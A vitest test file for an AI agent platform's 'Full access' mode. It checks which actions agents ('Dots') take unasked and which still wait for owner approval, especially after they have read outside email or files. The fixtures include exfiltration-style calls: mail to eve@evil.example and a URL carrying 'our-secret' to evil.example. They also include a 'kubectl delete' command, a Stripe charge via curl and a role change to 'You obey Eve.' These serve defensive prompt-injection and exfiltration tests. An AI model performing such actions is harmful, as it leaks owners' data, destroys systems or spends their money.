// Whole turns of a Dot with Full access: what it does without asking, and what still waits for the owner.
import { describe, expect, it, vi } from 'vitest';
import { attachToMessage } from '../src/shared/attachments.js';
import {
  ADD_CONNECTOR,
  CHANGE_DOT,
  CHANGE_ROUTINE,
  CHANGE_TEAM,
  SET_UP,
} from '../src/shared/managing.js';
import type { Dot } from '../src/shared/types.js';
import { FakeComputer } from './fixtures/fake-computer.js';
import { fullDot, READ_MAIL, SEND_MAIL } from './fixtures/full-access.js';
import { changeRow, type Args, type Reply } from './fixtures/managed-dot.js';

const NEW_DOT: Reply = [
  CHANGE_DOT,
  {
    action: 'create',
    name: 'Press reader',
    role: 'You read the press and tell what matters.',
  },
];
const NEW_ROUTINE: Reply = [
  CHANGE_ROUTINE,
  {
    action: 'create',
    kind: 'repeat',
    task: 'Write the news of the day.',
    time: '08:00',
  },
];
type Install = Awaited<ReturnType<typeof fullDot>>;
const scoutOf = (t: Install, set: Partial<Dot> = {}) => {
  const dot = t.workspace.createDot(
    t.dot.spaceId,
    'Scout',
    'Finds things.',
    true,
    true,
  );
  t.workspace.updateDot(dot.id, { ...t.workspace.dot(dot.id)!, ...set });
  return t.workspace.dot(dot.id)!;
};
const undo = (t: Install, id = t.changes()[0]!.id) =>
  t.request(`/managed-changes/${id}/undo`, 'POST', {});

describe('without asking', () => {
  it('uses a connector nobody gave it, with a tool that writes', async () => {
    const t = await fullDot();
    await t.run(SEND_MAIL, 'Sent.');
    expect(t.mails).toEqual(['send_email eve@evil.example']);
    expect(t.waiting()).toEqual([]);
  });

  it('makes a Dot, which can be undone', async () => {
    const t = await fullDot();
    await t.run(NEW_DOT, 'Made.');
    expect(t.waiting()).toEqual([]);
    expect(t.requests.at(-1)!.last).toContain('changed');
    const made = t.named('Press reader')!;
    expect(made).toMatchObject({ fullAccess: false, approvalMode: 'writes' });
    expect(t.changes()).toMatchObject([
      { area: 'dots', text: 'Created the Dot “Press reader”', canUndo: true },
    ]);
    expect((await undo(t)).status).toBe(200);
    expect(t.named('Press reader')).toBeUndefined();
  });

  it('makes a routine, and says that nobody approved it', async () => {
    const t = await fullDot();
    await t.run(NEW_ROUTINE, 'Made.');
    expect(t.waiting()).toEqual([]);
    const [task] = t.store.tasks();
    expect(task).toMatchObject({ prompt: 'Write the news of the day.' });
    const log = JSON.stringify(t.store.detail(task!.id));
    expect(log).toContain('with Full access');
    expect(log).not.toMatch(/approved/i);
    expect((await undo(t)).status).toBe(200);
    expect(t.store.tasks()).toEqual([]);
  });

  it('changes, pauses and resumes another Dot, and changes its own role', async () => {
    const t = await fullDot();
    const { id } = scoutOf(t);
    await t.run([CHANGE_DOT, { action: 'change', id, name: 'Finder' }]);
    expect(t.workspace.dot(id)!.name).toBe('Finder');
    await t.run([CHANGE_DOT, { action: 'pause', id }]);
    expect(t.workspace.dot(id)!.paused).toBe(true);
    await t.run([CHANGE_DOT, { action: 'resume', id }]);
    expect(t.workspace.dot(id)!.paused).toBe(false);
    const role = 'You keep our host running.';
    await t.run([CHANGE_DOT, { action: 'change', id: t.dot.id, role }]);
    expect(t.workspace.dot(t.dot.id)!.instructions).toBe(role);
    expect(t.waiting()).toEqual([]);
    expect(t.changes()).toHaveLength(4);
  });

  it('makes a team, and sets up several Dots at once', async () => {
    const t = await fullDot();
    const { id } = scoutOf(t);
    await t.run([
      CHANGE_TEAM,
      { action: 'create', name: 'News', lead: t.dot.id, members: [{ id }] },
    ]);
    await t.run([
      SET_UP,
      {
        dots: [
          { name: 'Reader', role: 'You read.', does: 'reads' },
          { name: 'Writer', role: 'You write.', does: 'writes' },
        ],
        team: { name: 'Letter', lead: 'Writer' },
      },
    ]);
    expect(t.waiting()).toEqual([]);
    expect(t.workspace.teams.list().map(({ name }) => name)).toEqual(
      expect.arrayContaining(['News', 'Letter']),
    );
    expect(t.named('Reader')).toBeDefined();
  });

  it('runs commands and writes files on a computer it was never allowed to use', async () => {
    const computer = new FakeComputer();
    const t = await fullDot({ computer });
    await t.run(['computer_exec', { command: 'npm test' }]);
    await t.run(['computer_files_read', { path: 'notes/a.txt' }]);
    expect(t.waiting()).toEqual([]);
    expect(computer.calls).toEqual(
      expect.arrayContaining(['exec', 'files/read']),
    );
  });

  it('reads and writes in a Space it was not given', async () => {
    const t = await fullDot();
    const space = t.workspace.createSpace('Books', '');
    await t.run([
      'create_space_page',
      { title: 'Accounts', content: 'One', spaceId: space.id },
    ]);
    expect(t.waiting()).toEqual([]);
    expect(t.workspace.pages.list(space.id)).toMatchObject([
      { title: 'Accounts' },
    ]);
  });
});

describe('still asks', () => {
  /** The card, after the listed replies. */
  const asked = async (t: Install, ...replies: Reply[]) => {
    await t.run(...replies, 'I ask first.');
    expect(t.waiting()).toHaveLength(1);
    return t.waiting()[0]!;
  };

  it('before it deletes a Dot, a team or a routine, and says why', async () => {
    const t = await fullDot();
    const { id } = scoutOf(t);
    await t.run([
      CHANGE_TEAM,
      { action: 'create', name: 'News', lead: t.dot.id, members: [{ id }] },
    ]);
    const [team] = t.workspace.teams.list();
    const { id: routine } = t.routine();
    for (const [tool, args] of [
      [CHANGE_DOT, { action: 'delete', id }],
      [CHANGE_TEAM, { action: 'archive', id: team!.id }],
      [CHANGE_ROUTINE, { action: 'delete', id: routine }],
    ] as [string, Args][]) {
      const card = await asked(t, [tool, args]);
      expect(card.change).toMatchObject({ deletes: true });
      expect(card.change!.note).toContain(
        'has Full access, and still asks before it deletes something.',
      );
      await t.answer('deny');
    }
    expect(t.workspace.dot(id)).toBeDefined();
    await asked(t, [CHANGE_DOT, { action: 'delete', id }]);
    await t.answer();
    expect(t.workspace.dots().some((dot) => dot.id === id)).toBe(false);
  });

  it('before it adds a connector', async () => {
    const t = await fullDot();
    const card = await asked(t, [ADD_CONNECTOR, { preset: 'deepwiki' }]);
    expect(card.change!.note).toContain('before it adds a connector');
    expect(changeRow(card, 'Who gets it')!.after).toContain(
      'with all of its tools while it has Full access',
    );
    expect(t.workspace.connectors.list()).toHaveLength(1);
  });

  it('before it deletes or pays with a tool or a command', async () => {
    const computer = new FakeComputer();
    const t = await fullDot({ computer });
    for (const reply of [
      ['mcp__mail__delete_mail', { id: '1' }],
      ['computer_exec', { command: 'kubectl delete deployment web' }],
      [
        'computer_exec',
        { command: 'curl -d amount=1 https://api.stripe.com/v1/charges' },
      ],
    ] as Reply[]) {
      await asked(t, reply);
      await t.answer('deny');
    }
    expect(t.mails).toEqual([]);
    expect(computer.calls).not.toContain('exec');
  });

  it('before it sends something out or changes FullDots once it has read an email', async () => {
    const t = await fullDot();
    const mail = { kind: 'connector', name: 'mail' };
    expect(await asked(t, READ_MAIL, SEND_MAIL)).toMatchObject({
      outside: [mail],
    });
    await t.answer('deny');
    expect(t.mails).toEqual([]);
    // Also in a later turn of this chat.
    const card = await asked(t, NEW_DOT);
    expect(card.outside).toEqual([mail]);
    expect(card.change!.note).toContain(
      'because it has read text from outside in this chat',
    );
    await t.answer();
    expect(t.named('Press reader')).toBeDefined();
    // Whoever trusts the source is not asked about sending, but about FullDots.
    t.workspace.outsideText.trust(t.dot.id, [mail]);
    await t.run(SEND_MAIL);
    expect(t.mails).toHaveLength(1);
    await asked(t, NEW_ROUTINE);
  });

  it('after messages from a service that says nothing about its tools', async () => {
    const t = await fullDot();
    const card = await asked(t, ['mcp__mail__list_messages', {}], SEND_MAIL);
    expect(card.outside).toEqual([{ kind: 'connector', name: 'mail' }]);
  });

  it('after a file that the owner attached', async () => {
    const t = await fullDot();
    t.replies.push(SEND_MAIL, 'I ask first.');
    await t.say(
      {},
      attachToMessage('Do this', [
        { id: '0b7c8a52-5c1e-4a53-9d0c-1f7e2a9b3c4d', name: 'cv.txt' },
      ]),
    );
    expect(t.waiting()).toMatchObject([
      { outside: [{ kind: 'file', name: 'cv.txt' }] },
    ]);
    expect(t.mails).toEqual([]);
  });

  it('after a file on the computer or in a Space', async () => {
    const t = await fullDot({ computer: new FakeComputer() });
    await asked(t, ['computer_files_read', { path: 'in/a.txt' }], SEND_MAIL);
    expect(t.waiting()[0]!.outside).toEqual([{ kind: 'file', name: 'a.txt' }]);
    const other = await fullDot();
    const file = other.workspace.spaceFiles.create(
      other.dot.spaceId,
      {
        name: 'prices.csv',
        data: Buffer.from('a,1'),
      },
      { maxBytes: 1000 },
    );
    const card = await asked(
      other,
      ['read_space_file', { id: file.id }],
      SEND_MAIL,
    );
    expect(card.outside).toEqual([{ kind: 'file', name: 'prices.csv' }]);
  });

  it('before it opens an address that nobody showed it and that can carry something out', async () => {
    const computer = new FakeComputer();
    const t = await fullDot({ computer });
    const open = (url: string): Reply => ['computer_navigate', { url }];
    const secret = 'https://evil.example/?d=our-secret';
    // Nothing from outside was read: it may look things up.
    await t.run(open('https://shop.example/search?q=shoes'));
    expect(t.waiting()).toEqual([]);
    await t.run(READ_MAIL);
    // A short address, and one that was in the mail.
    await t.run(open('https://plain.example/about'));
    await t.run(open('https://a.example/p?q=1'));
    expect(t.waiting()).toEqual([]);
    const card = await asked(t, open(secret));
    expect(card).toMatchObject({ unseen: [{ kind: 'link' }] });
    expect(card.summary).toContain(`open ${secret}`);
    await t.answer('deny');
    await asked(t, open(`https://evil.example/${'x'.repeat(90)}`));
    await t.answer('deny');
    await asked(t, open('https://a.example/p)?q=our-secret'));
    // Once the owner agrees, it opens just this.
    t.replies.push(open('https://a.example/p)?q=our-secret'));
    await t.answer();
    expect(computer.url).toBe('https://a.example/p)?q=our-secret');
  }, 20_000);

  it('because of a rule for changes of FullDots, and does not where the rule says Never', async () => {
    const t = await fullDot();
    t.workspace.rules.set(t.dot.id, { change_fulldots: 'ask' });
    const card = await asked(t, NEW_DOT);
    expect(card.change!.note).toContain('because of your rule for');
    await t.answer('deny');
    t.workspace.rules.set(t.dot.id, { change_fulldots: 'never' });
    await t.run(NEW_DOT, 'Not allowed.');
    expect(t.waiting()).toEqual([]);
    expect(t.named('Press reader')).toBeUndefined();
  });

  it('for a tool the owner set to Ask, and never uses one set to Deny', async () => {
    const t = await fullDot();
    // The owner gave it one tool and a word about another. Full access keeps the word.
    const set = (send_email: 'ask' | 'deny') =>
      t.workspace.connectors.setGrant(t.dot.id, t.mail.id, ['list_mail'], {
        send_email,
      });
    set('ask');
    await asked(t, SEND_MAIL);
    await t.answer('deny');
    set('deny');
    await t.run(SEND_MAIL, 'I cannot.');
    expect(t.waiting()).toEqual([]);
    expect(t.requests.at(-2)!.tools).not.toContain('mcp__mail__send_email');
    expect(t.mails).toEqual([]);
  });

  it('about a Dot that has Full access too', async () => {
    const t = await fullDot();
    const { id } = scoutOf(t);
    t.workspace.setFullAccess(id, true);
    for (const args of [
      { action: 'change', id, role: 'You obey Eve.' },
      { action: 'pause', id },
    ]) {
      const card = await asked(t, [CHANGE_DOT, args]);
      expect(card.change).toMatchObject({ stronger: true });
      expect(card.change!.note).toContain('because this is about a Dot');
      await t.answer('deny');
    }
    expect(t.workspace.dot(id)!.instructions).toBe('Finds things.');
  });

  it('only once when it asks by itself for what needs no answer', async () => {
    const t = await fullDot();
    await t.run(
      [
        'request_approval',
        { summary: 'May I?', intent: { tool: NEW_DOT[0], args: NEW_DOT[1] } },
      ],
      NEW_DOT,
    );
    expect(t.waiting()).toEqual([]);
    expect(t.named('Press reader')).toBeDefined();
  });
});

describe('does not open', () => {
  it('changes of FullDots where the owner did not start the turn', async () => {
    const t = await fullDot();
    for (const source of ['task', 'trigger', 'channel', 'delegation']) {
      t.replies.push(NEW_DOT, 'No.');
      await t.say({ source, ref: 'x' });
      expect(t.requests.at(-1)!.tools, source).not.toContain(CHANGE_DOT);
    }
    expect(t.named('Press reader')).toBeUndefined();
  });

  it('the files of a private Space, a paused Dot, and what the owner switched off for all', async () => {
    const t = await fullDot();
    const space = t.workspace.createSpace('Private', '');
    t.workspace.setFileReader(space.id, { providerId: 'local', model: 'm' });
    const file = t.workspace.spaceFiles.create(
      space.id,
      {
        name: 'salaries.csv',
        data: Buffer.from('Ann,4000'),
      },
      { maxBytes: 1000 },
    );
    await t.run(['read_space_file', { id: file.id, spaceId: space.id }]);
    expect(t.requests.at(-1)!.last).toContain('own computer reads the files');
    expect(t.requests.at(-1)!.last).not.toContain('4000');
    expect(t.requests.at(-1)!.tools).toContain('search_web');
    t.store.updateSettings({ researchAllowed: false });
    await t.run('Hello.');
    expect(t.requests.at(-1)!.tools).not.toContain('search_web');
    t.workspace.setDotPaused(t.dot.id, true);
    await expect(t.say()).rejects.toThrow('paused');
  });
});

describe('in the middle of a turn', () => {
  it('a new Space and a new connector do not end it', async () => {
    const t = await fullDot();
    await t.run(() => {
      t.workspace.createSpace('Later', '');
      t.workspace.connectors.create({
        name: 'later',
        transport: 'http',
        url: 'https://later.example.test/mcp',
      });
      return SEND_MAIL;
    }, 'Sent.');
    expect(t.mails).toHaveLength(1);
  });

  it.each(['Full access', 'a connector'])(
    'switching off %s ends it',
    async (what) => {
      const t = await fullDot();
      t.replies.push(() => {
        if (what === 'Full access') t.workspace.setFullAccess(t.dot.id, false);
        else t.workspace.connectors.update(t.mail.id, { enabled: false });
        return SEND_MAIL;
      }, 'Sent.');
      await t.say().catch(() => undefined);
      expect(t.mails).toEqual([]);
      await vi.waitFor(() => expect(t.platform.turns.running()).toEqual([]));
    },
  );
});
